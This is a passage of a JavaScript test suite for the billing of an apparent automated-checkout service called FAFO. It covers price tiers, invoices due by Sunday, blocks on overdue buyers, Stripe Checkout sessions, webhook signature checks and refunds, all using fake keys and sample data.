    assert.deepEqual(idx("upgraded"), idx("fresh"), "every index");
  });
  stopWorker(workers.pop());
  await new Promise((r) => setTimeout(r, 1500));
  // With the monthly plan offered (BILLING_MONTHLY=on), as it was until the owner removed it on 2026-11-12: these tests go
  // through it. Without it, below.
  await startWorker("billing", APPROVAL_PORT + 4, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "MIN_ACCOUNT_AGE_DAYS=0", ...STRIPE, "STRIPE_SECRET_KEY=fake_live_key_not_real", "BILLING_MONTHLY=on"], "approval");
  const hookAt = (raw, opts = {}) => {
    const t = opts.t ?? Math.floor(Date.now() / 1000);
    const v1 = createHmac("sha256", opts.secret ?? "fake_webhook_secret_not_real").update(`${t}.${raw}`).digest("hex");
    return fetchOnce(BASE + "/stripe/webhook", { method: "POST", headers: { "content-type": "application/json", ...(opts.header === null ? {} : { "stripe-signature": opts.header ?? `t=${t},v1=deadbeef,v1=${v1}` }) }, body: raw });
  };
  const event = (type, object, extra = {}) => JSON.stringify({ id: "evt_" + rid().slice(0, 16), object: "event", api_version: "2026-09-30.endive", type, livemode: true, created: Math.floor(Date.now() / 1000), data: { object }, ...extra });
  const hook = async (type, object, extra) => { const r = await hookAt(event(type, object, extra)); await r.text(); return r.status; };
  const checkout = async (key, body) => { const r = await api("/billing/checkout", key, body); return { status: r.status, body: await r.json() }; };
  const lineOf = async (key, orderNo) => (await billOf(key)).lines.find((l) => l.orderNo === orderNo);
  const lastStripe = (method, path) => stripeCalls.filter((c) => c.method === method && (path instanceof RegExp ? path.test(c.path) : c.path === path)).at(-1);
  const posts = (from) => webhookPosts.slice(from).map((m) => m.content);
  let tessKey, umaKey, tessAcct, tessHash, umaHash, tessCus;
  // Its total ($59.98 with tax) prices it (2026-11-16): about $53.79 before tax (5998 / 1.115, taking off the most US sales
  // tax can be), so $10. billNo: an order whose amount isn't known (a sender's FAFO before 1.9.154 sends a total, so only
  // an order with none), at the price when the amount isn't known (the Billing page's box).
  const billEv = (o) => ({ account: tessAcct, store: "target", storeName: "Target", orderNo: "TB-1", item: "Sample Booster Bundle", qty: "2", total: "$59.98", stage: "placed", at: today, ...o });
  const billNo = (o) => billEv({ total: "", ...o });
  // The Billing page's box for the price when an order's amount isn't known (2026-11-16; the price per checkout until then).
  const BOX_RE = (value) => new RegExp(`<label for="price">Price when the amount isn't known</label>[\\s\\S]*?<input id="price" name="price" value="${value}"[^>]*>[\\s\\S]*?value="price">Save</button></div>\\s*<p class="hint">For checkouts FAFO can't tell the amount of \\(a buyer's FAFO that hasn't updated, or one you add without an amount\\)\\. From now on; ones already on an invoice keep their price\\. Friends and Family always pay \\$5\\.</p>`);
  // The tiers by the order's amount before tax, as GET /billing gives them (prices.tiers), and the Billing page's words for them.
  // Since 2026-11-20 (the owner: "Under $50: $5, $50 to $99.99: $10, $100 and over: $15"), three; until then five, up to $25 from $200.
  const TIERS = [{ below: 5000, price: 500 }, { below: 10000, price: 1000 }, { below: null, price: 1500 }];
  const TIER_LIST = "$5 under $50, $10 from $50 and $15 from $100", TIER_WORDS = TIER_LIST + ", by the order's amount before tax";
  const alerts = async (events) => { const r = await api("/alerts", bobKey, { events }); assert.equal(r.status, 200); return r.json(); };
  await test("payments on: the first request notes when, and with no price saved the price per checkout is $10 (the channel hears $5 → $10 once); buyers approved before are Friends and Family (who always pay $5, with no plan to pick), keys made by hand too, and the FAFO that sends order alerts is the owner's", async () => {
    const p0 = webhookPosts.length;
    const g = await billOf(ginaKey);
    const { report, ...rest } = g;
    assert.deepEqual({ ...rest, now: 0 }, { on: true, mode: "live", exempt: null, family: true, plan: "checkout", nextPlan: null, block: null, now: 0, plans: ["checkout"],
      prices: { checkout: 500, family: 500, monthly: 2500, extra: 2500, monthlySlots: 10, extraSlots: 15, extraMax: 1, dueDays: 3, dueRule: "sunday", dueTz: "America/New_York", tiers: TIERS, unknown: 1000 },
      sub: null, lines: [], owed: 0, overdue: 0, paid30: 0, payments: [] }, "with the monthly plan offered, still none for Friends and Family");
    const famFrom = Number(dbRows("SELECT v FROM billing_config WHERE k = 'family_from:live'")[0].v);
    assert.ok(report === null || report.from === DUE.addDays(DUE.etDay(famFrom), 1), "their FAFO reports checkouts from the Eastern day after Friends and Family were charged");
    const bob = await billOf(bobKey);
    assert.deepEqual([bob.exempt, bob.family, bob.prices.checkout, bob.prices.family, bob.prices.unknown, bob.prices.tiers], ["owner", false, 1000, 500, 1000, TIERS], "the owner's own FAFO is never charged");
    // The worker before had $5 to start: with none saved, the channel hears the price is $10 now, once (priceTen), and
    // $10 is saved, so the worker before (which read none as $5) bills $10 too while it still answers.
    assert.deepEqual(posts(p0), ["💲 Price when the amount isn't known: $5 → $10 (from now on; checkouts already on an invoice keep their price)"]);
    assert.deepEqual(dbRows("SELECT v FROM billing_config WHERE k = 'price:checkout'"), [{ v: "1000" }], "$10 saved");
    assert.ok(Math.abs(parseInt(dbRows("SELECT v FROM billing_config WHERE k = 'price_ten'")[0].v, 10) - Date.now()) < 300000, "the marker");
    const gh = await billOf(GH_KEY);
    assert.deepEqual([gh.exempt, gh.family, gh.plan], [null, true, "checkout"], "a key made by hand");
    assert.equal(webhookPosts.length, p0 + 1, "told once");
    const since = Number(dbRows("SELECT v FROM billing_config WHERE k = 'on_since:live'")[0].v);
    assert.ok(Math.abs(since - Date.now()) < 300000, "noted when payments came on");
    assert.ok(Math.abs(famFrom - since) < 300000, "and when Friends and Family were charged, the first time a request saw payments on");
    const moved = Number(dbRows("SELECT v FROM billing_config WHERE k = 'due_sunday'")[0].v);
    assert.ok(Math.abs(moved - Date.now()) < 300000, "and when lines from before were moved onto the Sunday rule (there were none)");
    const adm = await (await adminGet("/admin/billing")).json();
    assert.deepEqual([adm.onSince.live, adm.familyFrom.live, adm.dueSunday, adm.prices.checkout, adm.prices.family, adm.prices.unknown, adm.prices.tiers], [since, famFrom, moved, 1000, 500, 1000, TIERS]);
    assert.ok(Math.abs(adm.priceTen - Date.now()) < 300000);
    // Two days back, with the licenses issued before it, so the orders below (dated today) are from after payments began and
    // after Friends and Family were charged. And the hour after the move, while a worker from before could still write 3-day
    // due dates, ended: the tests' own due dates aren't moved.
    sqlRun(`UPDATE billing_config SET v = '${since - 2 * 86400000}' WHERE k IN ('on_since:live', 'family_from:live')`);
    sqlRun(`UPDATE billing_config SET v = '${moved - 2 * 3600000}' WHERE k = 'due_sunday'`);
    sqlRun(`UPDATE licenses SET issued_at = issued_at - ${2 * 86400000} WHERE issued_at <= ${since}`);
    assert.equal((await billOf(ginaKey)).family, true, "still Friends and Family");
  });
  await test("Friends and Family are never refused for want of a plan; an order on an account given to them is billed at their price, due by the end of the Sunday after it", async () => {
    sqlRun(`INSERT OR IGNORE INTO accounts (store, email, email_norm, password, added_at, offer_id) VALUES ${Array.from({ length: 8 }, (_, i) => `('*', 'bill.pool${i + 1}@example.com', 'bill.pool${i + 1}@example.com', 'Sample-Pw-${i + 1}', ${Date.now()}, 'test')`).join(", ")}`);
    const r = await submit(vicKey, [ownFile([["Vic Fam", ""]], 1)], { name: "Vic", on: 30 });
    assert.equal(r.status, 200, await r.clone().text());
    const acct = dbRows(`SELECT email FROM accounts WHERE key_hash = '${hashOf(vicKey)}' AND store = 'target' AND profile = 'Vic Fam'`)[0].email;
    const a = await alerts([billEv({ account: acct, orderNo: "VF-1" })]);
    assert.equal(a.sent, 1, "the alert still reaches them");
    const st = await billOf(vicKey), l = st.lines[0];
    assert.deepEqual([st.exempt, st.family, st.plan, st.block, st.lines.length], [null, true, "checkout", null, 1]);
    assert.deepEqual([l.orderNo, l.amount, l.state, l.source, l.profile], ["VF-1", 500, "due", "alert", "Vic Fam"]);
    assert.equal(l.dueAt, dueFor(today, l.createdAt));
    assert.equal(new Date(l.dueAt).getUTCDay(), 1, "a Sunday's end in Eastern time is Monday in UTC");
    const lim = await (await api("/slots/limit", vicKey)).json();
    assert.deepEqual([lim.limit, lim.stores, lim.canRequest, lim.plan], [20, { target: 20, pokemoncenter: 20, costco: 20 }, true, undefined], "their limits are as approved");
  });
  await test("a buyer approved after payments began is refused until they pick a plan (402); the channel hears once", async () => {
    tessKey = await newBuyer("tess"); tessHash = hashOf(tessKey);
    const st = await billOf(tessKey);
    assert.deepEqual([st.exempt, st.plan, st.block], [null, null, { reason: "no-plan", text: "Pick a plan to submit." }]);
    const before = webhookPosts.length, files = [ownFile([["Tess Own", "tess.own@example.com"]]), loginsFile(["tess.own@example.com"])];
    const r = await submit(tessKey, files, { name: "Tess" });
    assert.equal(r.status, 402); assert.equal(r.headers.get("cache-control"), "no-store");
    assert.deepEqual(await r.json(), { error: "Pick a plan to submit.", billing: { reason: "no-plan", due: 0, overdue: 0, n: 0 } });
    assert.deepEqual(posts(before), ["⛔ **Tess** tried to send 1 slot: they haven't picked a plan · on an older FAFO that can't show why: ask them to restart FAFO or reload app.fafoaco.com"]);
    const again = await submit(tessKey, files, { name: "Tess", on: 3 });
    assert.equal(again.status, 402);
    assert.equal(webhookPosts.length, before + 1, "once every 6 hours");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM submissions WHERE key_hash = '${tessHash}'`)[0].n, 0, "nothing recorded, nothing posted");
    assert.equal(dbRows(`SELECT last_on FROM billing_people WHERE key_hash = '${tessHash}'`)[0].last_on, 3, "how many they have on");
  });
  let tessBatch;
  await test("picking pay per checkout lets them submit; an assigned account and their own login go out", async () => {
    const p = await (await api("/billing/plan", tessKey, { plan: "checkout" })).json();
    assert.deepEqual([p.plan, p.block], ["checkout", null]);
    assert.equal((await api("/billing/plan", tessKey, { plan: "monthly" })).status, 400, "the monthly plan goes through Stripe");
    tessBatch = "tb" + rid();
    const r = await submit(tessKey, [ownFile([["Tess Own", "tess.own@example.com"], ["Tess Both", "both.own@example.com"], ["Tess Given", ""]], 1), loginsFile(["tess.own@example.com", "both.own@example.com"])],
      { name: "Tess", on: 3, batch: tessBatch, stores: [{ name: "Target", n: 3, seller: 1 }] });
    assert.equal(r.status, 200, await r.clone().text());
    tessAcct = dbRows(`SELECT email FROM accounts WHERE key_hash = '${tessHash}' AND store = 'target' AND profile = 'Tess Given'`)[0].email;
    assert.deepEqual(windowsOf(tessBatch).map((x) => [x.profile, x.acct_hash]), [["Tess Own", acctOf("tess.own@example.com")], ["Tess Both", acctOf("both.own@example.com")]]);
  });
  await test("an order on an account given to them goes on their invoice: $10 (its $59.98 total: about $53.79 before tax), due by the end of the Sunday after it (Eastern time)", async () => {
    assert.equal((await alerts([billEv({ orderNo: "tb-1001" })])).sent, 1);
    const st = await billOf(tessKey), l = st.lines[0];
    assert.equal(st.lines.length, 1);
    const { id, createdAt, dueAt, ...rest } = l;
    assert.deepEqual(rest, { store: "target", storeName: "Target", orderNo: "TB-1001", item: "Sample Booster Bundle", qty: "2", orderAt: today, source: "alert", amount: 1000,
      state: "due", paidAt: null, acctHash: acctOf(tessAcct), profile: "Tess Given", disputable: false, basis: 5379, basisFrom: "total", basisTotal: "$59.98" });
    assert.equal(dueAt, dueFor(today, createdAt));
    assert.ok(dueAt > createdAt && dueAt - createdAt < 9 * DAY, "this week's Sunday, or next week's on a Sunday (in Eastern time: on a Saturday evening there it can be 8 days and some hours)");
    assert.deepEqual([st.owed, st.overdue, st.block], [1000, 0, null]);
    await alerts([billEv({ orderNo: "TB-1001", stage: "shipped" }), billEv({ orderNo: "TB-1001" })]);
    assert.equal((await billOf(tessKey)).lines.length, 1, "one line per order");
  });
  await test("only the tracking changed (trackOnly, page 1.9.164): no line for an order not billed yet, and a canceled step voids none", async () => {
    const trk = [{ number: "1ZTB00000000000001", carrier: "ups" }];
    assert.equal((await alerts([billEv({ orderNo: "TB-TRK", tracking: trk, trackOnly: true })])).sent, 0);
    assert.equal(await lineOf(tessKey, "TB-TRK"), undefined, "never billed");
    await alerts([billEv({ orderNo: "TB-1001", stage: "canceled", tracking: trk, trackOnly: true })]);
    assert.equal((await lineOf(tessKey, "TB-1001")).state, "due", "still due");
    assert.equal(dbRows("SELECT tracking FROM alert_details WHERE order_no = 'TB-1001'")[0].tracking, JSON.stringify(trk), "its tracking kept");
  });
  await test("orders the owner sends a buyer go on no invoice, on any account, and a cancel sent with them voids nothing", async () => {
    const id = (await hashOfKey(tessKey.toUpperCase())).slice(0, 16), before = (await billOf(tessKey)).lines.length;
    const ev = (o) => ({ store: "target", storeName: "Target", item: "Sample Booster Bundle", qty: "1", total: "$10.00", stage: "placed", at: today, shipTo: "Tess Sample",
      shipAddr: "1 Main St, Austin, TX 78701", tracking: [], ...o });
    const r = await api("/alerts/share", bobKey, { to: id, events: [ev({ orderNo: "TS-1" }), ev({ orderNo: "TS-2", account: tessAcct, auto: true }), ev({ orderNo: "TB-1001", account: tessAcct, stage: "canceled" })] });
    assert.equal(r.status, 200);
    assert.deepEqual((await r.json()).res, ["sent", "sent", "sent"]);
    assert.equal((await billOf(tessKey)).lines.length, before, "no line for them");
    assert.equal((await lineOf(tessKey, "TB-1001")).state, "due", "the cancel sent with them voids nothing");
  });
  // Add to their invoice (1.9.161; the owner, 2026-11-19: "Is there a way to invoice him automatically anytime I use the function
  // send to buyer"): an event sent with bill puts the order on that buyer's invoice as the Billing page's Add a checkout does.
  const shareEv = (o) => ({ store: "target", storeName: "Target", item: "Sample Elite Trainer Box", qty: "1", total: "$133.80", stage: "placed", at: today, shipTo: "Tess Sample",
    shipAddr: "1 Main St, Austin, TX 78701", tracking: [], ...o });
  const shareTo = async (key, events) => { const r = await api("/alerts/share", bobKey, { to: (await hashOfKey(key.toUpperCase())).slice(0, 16), events }); assert.equal(r.status, 200); return r.json(); };
  await test("Add to their invoice: an order sent with bill goes on their invoice, priced by its amount before tax ($15 on $120.00), as added by the seller, due by the end of the Sunday after it; sent again it's there once", async () => {
    const before = (await billOf(tessKey)).lines.length;
    const r = await shareTo(tessKey, [shareEv({ orderNo: "ts-b1", bill: true, sub: "$120.00", account: "Tess.Own@example.com" })]);
    assert.deepEqual([r.res, r.bill], [["sent"], ["added"]]);
    const l = await lineOf(tessKey, "TS-B1");
    assert.deepEqual([l.source, l.amount, l.state, l.orderAt, l.item, l.basis, l.basisFrom, l.acctHash, l.profile], ["owner", 1500, "due", today, "Sample Elite Trainer Box", 12000, "sub", acctOf("tess.own@example.com"), ""]);
    assert.equal(l.dueAt, dueFor(today, l.createdAt));
    const again = await shareTo(tessKey, [shareEv({ orderNo: "TS-B1", bill: true, sub: "$120.00" }), shareEv({ orderNo: "TS-B1", stage: "shipped", bill: true, sub: "$120.00" })]);
    assert.deepEqual([again.res, again.bill], [["already", "sent"], ["had", "had"]]);
    const st = await billOf(tessKey);
    assert.deepEqual([st.lines.length, st.lines.filter((x) => x.orderNo === "TS-B1").length], [before + 1, 1], "one line per order");
    // With no amount before tax, its total prices it as an alert's does ($59.98: about $53.79 before tax, so $10).
    const t = await shareTo(tessKey, [shareEv({ orderNo: "TS-B2", bill: true, total: "$59.98" })]);
    assert.deepEqual(t.bill, ["added"]);
    assert.deepEqual(await lineOf(tessKey, "TS-B2").then((x) => [x.amount, x.basis, x.basisFrom, x.basisTotal]), [1000, 5379, "total", "$59.98"]);
  });
  await test("Add to their invoice: the store canceling it takes it off, also one the owner moved to another buyer, never one paid or waived; an order already on their invoice, or on another buyer's, isn't added", async () => {
    const c = await shareTo(tessKey, [shareEv({ orderNo: "TS-B2", stage: "canceled", bill: true }), shareEv({ orderNo: "TS-NONE", stage: "canceled", bill: true })]);
    assert.deepEqual(c.bill, ["canceled", "none"]);
    assert.equal((await lineOf(tessKey, "TS-B2")).state, "canceled");
    // An order on their invoice already, from an alert for an account given to them: kept as it is.
    const had = await shareTo(tessKey, [shareEv({ orderNo: "TB-1001", account: tessAcct, bill: true, sub: "$500.00" })]);
    assert.deepEqual(had.bill, ["had"]);
    assert.deepEqual(await lineOf(tessKey, "TB-1001").then((x) => [x.source, x.amount, x.state]), ["alert", 1000, "due"]);
    // On another buyer's invoice: not on this one's too.
    const other = await shareTo(ginaKey, [shareEv({ orderNo: "TB-1001", bill: true })]);
    assert.deepEqual(other.bill, ["not"]);
    assert.equal(await lineOf(ginaKey, "TB-1001"), undefined);
    // Moved to another buyer (the review of 1.9.161): not on the second's invoice, and the store canceling it, sent to the
    // second, takes it off the first's.
    assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: "TS-MOVE", bill: true, sub: "$40.00" })])).bill, ["added"]);
    assert.deepEqual((await shareTo(ginaKey, [shareEv({ orderNo: "TS-MOVE", bill: true, sub: "$40.00" })])).bill, ["not"]);
    assert.deepEqual((await shareTo(ginaKey, [shareEv({ orderNo: "TS-MOVE", stage: "canceled", bill: true })])).bill, ["canceled"]);
    assert.equal((await lineOf(tessKey, "TS-MOVE")).state, "canceled");
    assert.equal(await lineOf(ginaKey, "TS-MOVE"), undefined);
    // One paid or waived stays as it is.
    for (const [no, col] of [["TS-PAID", "paid_at"], ["TS-WAIVED", "waived_at"]]) {
      assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: no, bill: true, sub: "$40.00" })])).bill, ["added"]);
      sqlRun(`UPDATE billing_lines SET ${col} = ${Date.now()} WHERE order_no = '${no}'`);
      assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: no, stage: "canceled", bill: true })])).bill, ["none"], no);
      assert.deepEqual(dbRows(`SELECT canceled_at FROM billing_lines WHERE order_no = '${no}'`).map((r) => r.canceled_at), [null], no);
      // Taken out again, so the totals later tests count are as before.
      sqlRun(`DELETE FROM billing_line_basis WHERE line_id IN (SELECT id FROM billing_lines WHERE order_no = '${no}')`);
      sqlRun(`DELETE FROM billing_lines WHERE order_no = '${no}'`);
    }
    // Taken off once it's done here, so the totals later tests count are as before.
    assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: "TS-B1", stage: "canceled", bill: true })])).bill, ["canceled"]);
    assert.equal((await lineOf(tessKey, "TS-B1")).state, "canceled");
  });
  await test("Add to their invoice: a remembered address's order on one of the buyer's own accounts when it wasn't out as their slot isn't billed; out as their slot, sent by hand, or on another account, it is", async () => {
    // tess.own@example.com is out as her Target slot (above): at Pokémon Center it's her own account, not a slot.
    const pkc = (o) => shareEv(Object.assign({ store: "pokemoncenter", storeName: "Pokémon Center", bill: true, sub: "$40.00" }, o));
    const auto = await shareTo(tessKey, [pkc({ orderNo: "TS-OWN1", auto: true, account: "Tess.Own@example.com" })]);
    assert.deepEqual([auto.res, auto.bill], [["sent"], ["not"]], "sent to her Dashboard, never billed");
    assert.equal(await lineOf(tessKey, "TS-OWN1"), undefined);
    const inWin = await shareTo(tessKey, [shareEv({ orderNo: "TS-OWN2", auto: true, account: "tess.own@example.com", bill: true, sub: "$40.00" })]);
    assert.deepEqual(inWin.bill, ["added"], "out as her slot that day");
    assert.deepEqual((await shareTo(tessKey, [pkc({ orderNo: "TS-OWN3", account: "tess.own@example.com" })])).bill, ["added"], "the owner sent it by hand");
    assert.deepEqual((await shareTo(tessKey, [pkc({ orderNo: "TS-OWN4", auto: true, account: "runner.acct@example.com" })])).bill, ["added"], "an account of the owner's");
    // On her invoice already (by hand above): a remembered address's send of it answers "had", not "not", so its cancel can
    // still take it off (the fourth review).
    assert.deepEqual((await shareTo(tessKey, [pkc({ orderNo: "TS-OWN3", auto: true, account: "tess.own@example.com" })])).bill, ["had"]);
    // An account given to her: billed as an order alert would bill it, never after she pulled that slot (the fourth review).
    const g = dbRows(`SELECT profile, batch FROM accounts WHERE key_hash = '${tessHash}' AND store = 'target' AND profile = 'Tess Given'`)[0];
    sqlRun(`INSERT INTO billing_pulled (key_hash, store, profile, batch, pulled_at) VALUES ('${tessHash}', 'target', '${g.profile}', '${g.batch}', ${Date.now() - 3 * 86400000})`);
    try {
      assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: "TS-GIV1", auto: true, account: tessAcct, bill: true, sub: "$40.00" })])).bill, ["not"], "after she pulled it");
      assert.equal(await lineOf(tessKey, "TS-GIV1"), undefined);
      assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: "TS-GIV2", account: tessAcct, bill: true, sub: "$40.00" })])).bill, ["added"], "by hand it is");
    } finally { sqlRun(`DELETE FROM billing_pulled WHERE key_hash = '${tessHash}' AND batch = '${g.batch}' AND profile = '${g.profile}'`); }
    assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: "TS-GIV3", auto: true, account: tessAcct, bill: true, sub: "$40.00" })])).bill, ["added"], "not pulled: billed");
    // An order from days before the account was given out: not billed by a remembered address, as an order alert wouldn't be
    // (the fifth review: it was billed as an account of the owner's).
    const gaWas = dbRows(`SELECT assigned_at FROM accounts WHERE key_hash = '${tessHash}' AND store = 'target' AND profile = 'Tess Given'`)[0].assigned_at;
    sqlRun(`UPDATE accounts SET assigned_at = ${Date.now() + 3 * 86400000} WHERE key_hash = '${tessHash}' AND store = 'target' AND profile = 'Tess Given'`);
    try {
      assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: "TS-GIV4", auto: true, account: tessAcct, bill: true, sub: "$40.00" })])).bill, ["not"]);
      assert.equal(await lineOf(tessKey, "TS-GIV4"), undefined);
    } finally { sqlRun(`UPDATE accounts SET assigned_at = ${gaWas} WHERE key_hash = '${tessHash}' AND store = 'target' AND profile = 'Tess Given'`); }
    // Taken off again, so the totals later tests count are as before.
    for (const [no, st] of [["TS-OWN2", "target"], ["TS-OWN3", "pokemoncenter"], ["TS-OWN4", "pokemoncenter"], ["TS-GIV2", "target"], ["TS-GIV3", "target"]])
      assert.deepEqual((await shareTo(tessKey, [shareEv({ orderNo: no, store: st, stage: "canceled", bill: true })])).bill, ["canceled"], no);
  });
  await test("Add to their invoice: Friends and Family pay $5 whatever the amount; the owner's own FAFO is never a buyer", async () => {
    const r = await shareTo(ginaKey, [shareEv({ orderNo: "GS-B1", bill: true, sub: "$250.00" })]);
    assert.deepEqual(r.bill, ["added"]);
    assert.deepEqual(await lineOf(ginaKey, "GS-B1").then((x) => [x.source, x.amount, x.basisFrom]), ["owner", 500, "family"]);
    assert.deepEqual((await shareTo(ginaKey, [shareEv({ orderNo: "GS-B1", stage: "canceled", bill: true })])).bill, ["canceled"]);
    assert.equal((await lineOf(ginaKey, "GS-B1")).state, "canceled", "taken off, so later tests see Gina paid up");
    const own = await api("/alerts/share", bobKey, { to: (await hashOfKey(bobKey.toUpperCase())).slice(0, 16), events: [shareEv({ orderNo: "OWN-B1", bill: true })] });
    assert.equal(own.status, 400);
    assert.equal(await lineOf(bobKey, "OWN-B1"), undefined);
  });
  await test("the store canceling an order before it's paid makes it free; the buyer's own report can't cancel an alert's line", async () => {
    const r = await (await api("/billing/checkouts", tessKey, { orders: [{ account: tessAcct, store: "target", orderNo: "TB-1001", at: today, stage: "canceled" }] })).json();
    assert.deepEqual(r, { ok: true, added: 0, canceled: 0, ignored: 1 });
    assert.equal((await lineOf(tessKey, "TB-1001")).state, "due");
    await alerts([billEv({ orderNo: "TB-1002" })]);
    await alerts([billEv({ orderNo: "TB-1002", stage: "canceled" })]);
    const st = await billOf(tessKey);
    assert.equal(st.lines.find((l) => l.orderNo === "TB-1002").state, "canceled");
    assert.equal(st.owed, 1000);
  });
  await test("an overdue checkout turns Submit off (402): overdue from the moment its due date has passed (Monday 00:00 Eastern), not before", async () => {
    sqlRun(`UPDATE billing_lines SET due_at = ${Date.now() + 60000} WHERE order_no = 'TB-1001'`);
    const soon = await billOf(tessKey);
    assert.deepEqual([soon.lines.find((l) => l.orderNo === "TB-1001").state, soon.block], ["due", null], "a minute before it's due");
    sqlRun(`UPDATE billing_lines SET due_at = ${Date.now() - 1} WHERE order_no = 'TB-1001'`);
    const gone = await billOf(tessKey);
    assert.deepEqual([gone.lines.find((l) => l.orderNo === "TB-1001").state, gone.block && gone.block.reason], ["overdue", "overdue"], "a millisecond after");
    sqlRun(`UPDATE billing_lines SET due_at = ${pastDue()} WHERE order_no = 'TB-1001'`);
    const st = await billOf(tessKey);
    assert.equal(st.lines.find((l) => l.orderNo === "TB-1001").state, "overdue");
    assert.deepEqual([st.overdue, st.block], [1000, { reason: "overdue", text: "1 checkout overdue: $10." }]);
    const r = await submit(tessKey, [ownFile([["Tess Own", "tess.own@example.com"]])], { on: 3 });
    assert.equal(r.status, 402);
    assert.deepEqual(await r.json(), { error: "1 checkout overdue: $10.", billing: { reason: "overdue", due: 1000, overdue: 1000, n: 1 } });
  });
  let pay1;
  await test("Pay opens one Stripe Checkout session for what's owed; asking again gives the same one", async () => {
    const n0 = sx.sessions.size;
    const r = await checkout(tessKey, { kind: "pay", web: "https://app.fafoaco.com", on: 3 });
    assert.equal(r.status, 200, JSON.stringify(r.body));
    pay1 = r.body;
    assert.deepEqual([pay1.amount, pay1.n], [1000, 1]); assert.match(pay1.url, /^https:\/\/checkout\.stripe\.test\/c\/pay\/cs_test_/);
    assert.equal(sx.sessions.size, n0 + 1);
    const cus = lastStripe("POST", "/v1/customers");
    assert.deepEqual(cus.params, { name: "tess", "metadata[fafo_license]": tessHash }); assert.equal(cus.idem, `cus:live:${tessHash}`);
    const c = lastStripe("POST", "/v1/checkout/sessions");
    tessCus = c.params.customer;
    assert.equal(c.auth, "Bearer fake_live_key_not_real"); assert.equal(c.version, "2026-09-30.endive"); assert.equal(c.idem, `pay:${pay1.pay}`);
    const expires = Number(c.params.expires_at);
    assert.ok(Math.abs(expires - (Date.now() / 1000 + 31 * 60)) < 120, "31 minutes");
    assert.deepEqual({ ...c.params, expires_at: 0 }, { mode: "payment", customer: tessCus, "line_items[0][price_data][currency]": "usd", "line_items[0][price_data][unit_amount]": "1000",
      "line_items[0][price_data][product_data][name]": "FAFO checkouts", "line_items[0][price_data][product_data][description]": "1 checkout: Target #TB-1001", "line_items[0][quantity]": "1",
      "payment_intent_data[metadata][fafo_pay]": pay1.pay, "allowed_payment_method_types[0]": "card", "allowed_payment_method_types[1]": "link", client_reference_id: pay1.pay,
      "metadata[fafo_license]": tessHash, "metadata[fafo_pay]": pay1.pay, success_url: `${BASE}/billing/done?s={CHECKOUT_SESSION_ID}&w=0`, cancel_url: `${BASE}/billing/done?c=1&w=0`, expires_at: 0 });
    const again = await checkout(tessKey, { kind: "pay" });
    assert.deepEqual(again.body, pay1); assert.equal(sx.sessions.size, n0 + 1, "no second session");
  });
  const sessionOf = (url) => sx.sessions.get(url.split("/").pop());
  await test("Stripe's webhook marks it paid and tells the channel once; a repeat changes nothing; a bad signature is refused", async () => {
    const s = sxPay(sessionOf(pay1.url).id), raw = event("checkout.session.completed", s), before = webhookPosts.length;
    const bad = [{ secret: "fake_other_secret_not_real" }, { header: null }, { header: "v1=abc" }, { t: Math.floor(Date.now() / 1000) - 301 }, { header: "t=1,v1=" }];
    for (const o of bad) { const r = await hookAt(raw, o); assert.equal(r.status, 400, JSON.stringify(o)); await r.text(); }
    assert.equal((await billOf(tessKey)).owed, 1000, "nothing changed");
    const r = await hookAt(raw);
    assert.equal(r.status, 200); assert.deepEqual(await r.json(), { received: true });
    const st = await billOf(tessKey);
    assert.deepEqual([st.lines.find((l) => l.orderNo === "TB-1001").state, st.owed, st.overdue, st.block], ["paid", 0, 0, null]);
    assert.deepEqual(st.payments.find((p) => p.id === pay1.pay), { id: pay1.pay, kind: "pay", status: "paid", amount: 1000, refund: 0 });
    assert.equal(st.paid30, 1000);
    assert.deepEqual(posts(before), ["💳 **Tess** paid $10 for 1 checkout"]);
    assert.equal((await hookAt(raw)).status, 200);
    assert.equal(webhookPosts.length, before + 1, "the same event again: nothing");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM billing_events WHERE type = 'checkout.session.completed'`)[0].n, 1, "logged");
    const n = stripeCalls.length;
    assert.equal((await hookAt(event("checkout.session.completed", s, { livemode: false }))).status, 200);
    assert.equal(stripeCalls.length, n, "a test-mode event is no business of live mode");
    await alerts([billEv({ orderNo: "TB-1001", stage: "canceled" })]);
    assert.equal((await lineOf(tessKey, "TB-1001")).state, "paid", "canceled after it was paid: stays paid (refunds are the owner's, in Stripe)");
  });
  await test("a checkout canceled while its session is open expires the session; the rest is paid in a new one", async () => {
    await alerts([billEv({ orderNo: "TB-2001" }), billEv({ orderNo: "TB-2002" })]);
    const p = await checkout(tessKey, { kind: "pay" });
    assert.deepEqual([p.status, p.body.amount, p.body.n], [200, 2000, 2]);
    await alerts([billEv({ orderNo: "TB-2001", stage: "canceled" })]);
    await new Promise((ok) => setTimeout(ok, 600));
    assert.equal(sessionOf(p.body.url).status, "expired", "Stripe was told");
    const st = await billOf(tessKey);
    assert.equal(st.payments.find((x) => x.id === p.body.pay).status, "expired");
    assert.deepEqual([st.lines.find((l) => l.orderNo === "TB-2002").state, st.owed], ["due", 1000], "the other is still owed");
    const p2 = await checkout(tessKey, { kind: "pay" });
    assert.deepEqual([p2.body.amount, p2.body.n], [1000, 1]); assert.notEqual(p2.body.url, p.body.url);
  });
  await test("a session paid after one of its checkouts was canceled refunds that $10", async () => {
    await alerts([billEv({ orderNo: "TB-3001" })]);
    const p = await checkout(tessKey, { kind: "pay" });
    assert.deepEqual([p.body.amount, p.body.n], [2000, 2], "a new session for both (the old one is expired first)");
    const s = sxPay(sessionOf(p.body.url).id);
    await alerts([billEv({ orderNo: "TB-3001", stage: "canceled" })]);
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(s.status, "complete", "too late to expire");
    const before = webhookPosts.length;
    assert.equal(await hook("checkout.session.completed", s), 200);
    const st = await billOf(tessKey);
    assert.deepEqual([st.lines.find((l) => l.orderNo === "TB-2002").state, st.lines.find((l) => l.orderNo === "TB-3001").state, st.owed], ["paid", "canceled", 0]);
    assert.deepEqual(st.payments.find((x) => x.id === p.body.pay), { id: p.body.pay, kind: "pay", status: "paid", amount: 2000, refund: 1000 });
